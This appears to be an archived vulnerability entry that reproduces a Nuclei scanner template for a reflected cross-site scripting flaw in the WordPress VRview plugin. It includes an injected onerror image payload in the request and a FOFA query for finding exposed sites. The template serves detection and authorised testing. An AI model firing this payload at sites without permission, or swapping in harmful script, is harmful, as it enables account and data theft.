---
title: 'vrview-xss: VRview Plugin - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: VRview Plugin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/vrview-xss.yaml
biupoc_url: https://poc.biu.life/ti/ywH2dOqjOXFPmJICNwBn-NfiOsXAv-9gYaOSR0Nl-6R0oyzinOWamjlkaqIT9CzheOA2Yl_HTZtrXWr4BMvhaP1nE6q5
references:
- https://wpscan.com/vulnerability/fdff61d9-f236-474f-ac3e-90def10c004b/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-vrview-cross-site-scripting-1-1-3/
- https://blog.mindedsecurity.com/2018/04/dom-based-cross-site-scripting-in.html
- https://pentest-tools.com/vulnerabilities-exploits/vrview-plugin-cross-site-scripting_25891
- https://www.wordfence.com/threat-intel/vulnerabilities/detail/vrview-113-and-wp-vr-view-16-reflected-cross-site-scripting
- https://patchstack.com/database/wordpress/plugin/vr-views/vulnerability/wordpress-vr-views-plugin-1-5-1-stored-cross-site-scripting-xss-vulnerability
---

# vrview-xss: VRview Plugin - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ywH2dOqjOXFPmJICNwBn-NfiOsXAv-9gYaOSR0Nl-6R0oyzinOWamjlkaqIT9CzheOA2Yl_HTZtrXWr4BMvhaP1nE6q5) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：VRview Plugin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The VRview plugin is a tool commonly used to embed and display 360-degree virtual reality content in web applications. However, improper input sanitization in the plugin allows attackers to inject malicious scripts into trusted websites. This vulnerability, classified as Cross-Site Scripting (XSS), could enable attackers to perform unauthorized actions or steal sensitive user data.

## PoC

```yaml
id: vrview-xss

info:
  name: VRview Plugin - Cross-Site Scripting
  author: ritikchaddha
  severity: high
  description: |
    The VRview plugin is a tool commonly used to embed and display 360-degree virtual reality content in web applications. However, improper input sanitization in the plugin allows attackers to inject malicious scripts into trusted websites. This vulnerability, classified as Cross-Site Scripting (XSS), could enable attackers to perform unauthorized actions or steal sensitive user data.
  reference:
    - https://blog.mindedsecurity.com/2018/04/dom-based-cross-site-scripting-in.html
  metadata:
    max-request: 2
    fofa-query: body="/wp-content/plugins/vrview/"
  tags: wp,wp-plugin,wordpress,vrview,xss,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        part: body
        words:
          - '/wp-content/plugins/vrview'
        internal: true

  - raw:
      - |
        GET /wp-content/plugins/vrview/vrview/?image=<img%20src=x%20onerror=alert(document.domain)> HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<img src=x onerror=alert(document.domain)>'

      - type: word
        part: content_type
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100c1ec273b004e3f192195d61fcbc8ecafef5be7a6e94b8ab30d62179e25e33b8302207b584954e58213664b9c0f06f52ee116f5a5446a5b02c4e93a940695448b2a97:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vrview-xss-vrview-plugin-cross-site-scripting.yaml`](../../pocs/2025/2025_vrview-xss-vrview-plugin-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/vrview-xss.yaml
- https://wpscan.com/vulnerability/fdff61d9-f236-474f-ac3e-90def10c004b/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-vrview-cross-site-scripting-1-1-3/
- https://blog.mindedsecurity.com/2018/04/dom-based-cross-site-scripting-in.html
- https://pentest-tools.com/vulnerabilities-exploits/vrview-plugin-cross-site-scripting_25891
- https://www.wordfence.com/threat-intel/vulnerabilities/detail/vrview-113-and-wp-vr-view-16-reflected-cross-site-scripting
- https://patchstack.com/database/wordpress/plugin/vr-views/vulnerability/wordpress-vr-views-plugin-1-5-1-stored-cross-site-scripting-xss-vulnerability
